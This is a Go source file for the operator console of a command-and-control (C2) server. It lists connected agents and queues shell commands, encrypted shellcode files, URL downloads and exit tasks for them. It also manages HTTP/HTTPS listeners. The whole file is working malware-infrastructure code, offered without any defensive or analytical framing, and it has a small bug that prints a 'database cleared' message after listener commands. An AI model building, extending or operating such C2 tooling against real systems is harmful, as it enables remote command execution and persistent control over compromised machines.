package main

import (
	"bufio"
	"fmt"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"

	"server/db"
	"server/listeners"
	"server/tasks"
)

func GetConsole() {
	reader := bufio.NewReader(os.Stdin)

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)
	defer signal.Stop(sigChan)

	inputChan := make(chan string)

	go func() {
		for {
			input, err := reader.ReadString('\n')
			if err != nil {
				close(inputChan)
				return
			}

			inputChan <- input
		}
	}()

	fmt.Println("shell v1.0")

	for {
		fmt.Print("C2> ")

		select {
		case <-sigChan:
			fmt.Println()
			continue

		case input, ok := <-inputChan:
			if !ok {
				return
			}

			input = strings.TrimSpace(input)

			if input == "" {
				continue
			}

			args := strings.Fields(input)

			switch args[0] {
			case "help":
				fmt.Println("help - Show commands")
				fmt.Println("clear - Clear terminal")
				fmt.Println("clearDB - Clear database")
				fmt.Println("exit - Exit shell")
				fmt.Println("list - show all agents")
				fmt.Println("task <agent_id> shell <command> - Queue shell task")
				fmt.Println("task <agent_id> shellcode <filename> - Queue encrypted file from shellcode/")
				fmt.Println("task <agent_id> exit - Queue exit task")
				fmt.Println("listener create <name> <host> <port> <http|https> [cert] [key] - create listener")
				fmt.Println("listener start <id> - start listener")
				fmt.Println("listener stop <id> - stop listener")
				fmt.Println("listener list - list all listeners")
				fmt.Println("listener info <id> - listener details")
				fmt.Println("listener delete <id> - delete listener")
			case "clear":
				fmt.Print("\033[2J\033[H")

			case "list":
				agents, err := db.AgentList()
				if err != nil {
					fmt.Println("Error loading agents:", err)
					continue
				}

				if len(agents) == 0 {
					fmt.Println("No agents connected.")
					continue
				}

				now := time.Now().Unix()
				fmt.Printf("%-36s %-16s %s\n", "ID", "IP", "LAST SEEN (s)")
				for _, a := range agents {
					ago := now - a.LastSeen
					if ago < 0 {
						ago = 0
					}
					fmt.Printf("%-36s %-16s %ds\n", a.ID, a.IP, ago)
				}

			case "task":
				if len(args) < 3 {
					fmt.Println("Usage: task <agent_id> shell <command> | task <agent_id> shellcode <filename> | task <agent_id> url| task <agent_id> exit")
					continue
				}

				agentID := args[1]
				if !db.AgentExists(agentID) {
					fmt.Println("Agent not found:", agentID)
					continue
				}

				switch args[2] {
				case "shell":
					if len(args) < 4 {
						fmt.Println("Usage: task <agent_id> shell <command>")
						continue
					}
					cmd := strings.Join(args[3:], " ")
					if err := tasks.TaskAdd(agentID, map[string]any{"shell": cmd}); err != nil {
						fmt.Println("Failed to queue task:", err)
						continue
					}
					fmt.Printf("Shell task queued for %s\n", agentID)

				case "shellcode":
					if len(args) < 4 {
						fmt.Println("Usage: task <agent_id> shellcode <filename>")
						continue
					}
					fileName := args[3]
					if err := tasks.QueueShellcodeFile(agentID, fileName, 32); err != nil {
						fmt.Println("Failed to queue shellcode:", err)
						continue
					}
					fmt.Printf("Shellcode '%s' queued for %s\n", fileName, agentID)
				case "url":
					if len(args) < 4 {
						fmt.Println("Usage: task <agent_id> url <url_image>")
						continue
					}
					url := args[3]
					if err := tasks.ImageDownloadWithUrl(agentID, url); err != nil {
						fmt.Println("failed image download")
						continue
					}
					fmt.Printf("image url '%s' sended  %s\n", url, agentID)

				case "exit":
					if err := tasks.TaskAdd(agentID, map[string]any{"exit": true}); err != nil {
						fmt.Println("Failed to queue task:", err)
						continue
					}
					fmt.Printf("Exit task queued for %s\n", agentID)

				default:
					fmt.Println("Unknown task type:", args[2])
				}
			case "clearDB":
				if err := db.ClearAll(); err != nil {
					fmt.Println("error:", err)
					continue
				}

			case "listener":
				if len(args) < 2 {
					fmt.Println("usage: listener <create|start|stop|list|info|delete> ...")
					continue
				}

				switch args[1] {
				case "create":
					// listener create <name> <host> <port> <http|https> [cert] [key]
					if len(args) < 6 {
						fmt.Println("usage: listener create <name> <host> <port> <http|https> [cert] [key]")
						continue
					}
					name, host, portStr, proto := args[2], args[3], args[4], args[5]
					port, err := strconv.Atoi(portStr)
					if err != nil {
						fmt.Println("invalid port:", portStr)
						continue
					}
					cert, key := "", ""
					if proto == "https" {
						if len(args) < 8 {
							fmt.Println("https requires cert + key")
							continue
						}
						cert, key = args[6], args[7]
					}
					id, err := db.ListenerCreate(name, host, port, proto, cert, key)
					if err != nil {
						fmt.Println("error:", err)
						continue
					}
					fmt.Printf("listener %d created (%s %s:%d %s)\n", id, name, host, port, proto)

				case "start":
					if len(args) < 3 {
						fmt.Println("usage: listener start <id>")
						continue
					}
					id, _ := strconv.ParseInt(args[2], 10, 64)
					if err := listeners.Start(id); err != nil {
						fmt.Println("error:", err)
						continue
					}
					fmt.Println("listener started")

				case "stop":
					id, _ := strconv.ParseInt(args[2], 10, 64)
					if err := listeners.Stop(id); err != nil {
						fmt.Println("error:", err)
						continue
					}
					fmt.Println("listener stopped")

				case "delete":
					id, _ := strconv.ParseInt(args[2], 10, 64)
					listeners.Stop(id)
					if err := db.ListenerDelete(id); err != nil {
						fmt.Println("error:", err)
						continue
					}
					fmt.Println("listener deleted")

				case "list":
					list, err := db.ListenerList()
					if err != nil {
						fmt.Println("error:", err)
						continue
					}
					if len(list) == 0 {
						fmt.Println("no listeners")
						continue
					}
					fmt.Printf("%-4s %-15s %-16s %-6s %-6s %-10s\n", "ID", "NAME", "HOST", "PORT", "PROTO", "STATUS")
					for _, l := range list {
						fmt.Printf("%-4d %-15s %-16s %-6d %-6s %-10s\n", l.ID, l.Name, l.Host, l.Port, l.Protocol, l.Status)
					}

				case "info":
					if len(args) < 3 {
						fmt.Println("usage: listener info <id>")
						continue
					}
					id, _ := strconv.ParseInt(args[2], 10, 64)
					l, err := db.ListenerGetByID(id)
					if err != nil {
						fmt.Println("error:", err)
						continue
					}
					if l == nil {
						fmt.Println("listener not found")
						continue
					}
					fmt.Printf("ID: %d\nName: %s\nHost: %s\nPort: %d\nProtocol: %s\nStatus: %s\n",
						l.ID, l.Name, l.Host, l.Port, l.Protocol, l.Status)
					if l.ErrorMsg != "" {
						fmt.Println("Error:", l.ErrorMsg)
					}

				default:
					fmt.Println("unknown listener command:", args[1])
				}
				fmt.Println("database cleared (agents + tasks)")
			case "exit":
				fmt.Println("Bye!")
				return

			default:
				fmt.Println("Unknown command:", args[0])
			}
		}
	}
}
